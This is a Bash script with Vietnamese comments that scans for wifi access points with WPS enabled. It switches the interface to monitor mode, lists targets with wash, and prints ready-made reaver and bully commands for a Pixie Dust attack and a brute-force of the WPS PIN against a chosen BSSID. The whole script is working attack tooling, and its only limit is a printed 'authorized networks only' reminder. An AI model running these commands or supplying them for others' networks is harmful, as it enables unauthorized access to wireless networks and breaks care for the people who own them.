#!/usr/bin/env bash
# Quét AP bật WPS + hướng dẫn Pixie Dust / Reaver
# Usage: sudo ./wps-scan.sh [SSID] [iface]
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

SSID="${1:-}"
IFACE="${2:-wlan0}"
MON="${IFACE}mon"
BSSID=""

if [[ $EUID -ne 0 ]]; then
  echo "Chạy: sudo $0 [SSID] [iface]"
  exit 1
fi

command -v wash >/dev/null || {
  echo "[-] Thiếu wash — cài: sudo pacman -S reaver"
  echo "    (gói reaver chứa wash trên Arch/CachyOS)"
  exit 1
}

cleanup() {
  airmon-ng stop "$MON" 2>/dev/null || true
  systemctl start NetworkManager 2>/dev/null || true
}
trap cleanup EXIT

if [[ -n "$SSID" ]]; then
  target_resolve "$SSID" "$IFACE" 2>/dev/null || {
    echo "[-] Không resolve SSID '$SSID' — quét toàn bộ WPS"
    SSID=""
  }
fi

echo "=== WPS scan ==="
airmon-ng check kill 2>/dev/null || true
airmon-ng start "$IFACE" 2>/dev/null || { echo "[-] Không tạo $MON"; exit 1; }
sleep 2

echo ""
echo "[*] AP có WPS bật (wash — Ctrl+C để dừng sớm):"
echo "    BSSID          Ch  WPS Lck Vendor    ESSID"
echo "    ------------------------------------------------"
wash -i "$MON" 2>/dev/null | tee /tmp/wps-scan-$$.txt || true

if [[ -n "${BSSID:-}" ]]; then
  echo ""
  if grep -qi "$BSSID" /tmp/wps-scan-$$.txt 2>/dev/null; then
    echo "[+] $SSID ($BSSID) có WPS trong scan:"
    grep -i "$BSSID" /tmp/wps-scan-$$.txt || true
  else
    echo "[-] $BSSID không thấy trong wash — WPS có thể tắt hoặc ẩn"
  fi
fi

rm -f /tmp/wps-scan-$$.txt

echo ""
echo "=== Tấn công WPS (chỉ mạng được phép) ==="
echo ""
echo "Pixie Dust (offline, 1 lần thử PIN — thử trước):"
if [[ -n "${BSSID:-}" ]]; then
  echo "  sudo reaver -i $MON -b $BSSID -K 1 -vv"
else
  echo "  sudo reaver -i $MON -b <BSSID> -K 1 -vv"
fi
echo ""
echo "Reaver online brute PIN (chậm, router hay lockout):"
if [[ -n "${BSSID:-}" ]]; then
  echo "  sudo reaver -i $MON -b $BSSID -vv -d 2 -T 1"
else
  echo "  sudo reaver -i $MON -b <BSSID> -vv"
fi
echo ""
echo "Bully (thay reaver):"
if command -v bully >/dev/null; then
  [[ -n "${BSSID:-}" ]] && echo "  sudo bully $MON -b $BSSID -S -F -B -v 3" \
    || echo "  sudo bully $MON -b <BSSID> -S -F -B -v 3"
else
  echo "  sudo pacman -S bully   # tùy chọn, AUR"
fi
echo ""
echo "Lưu ý: router mới thường patch Pixie / khóa WPS sau vài lần thử."
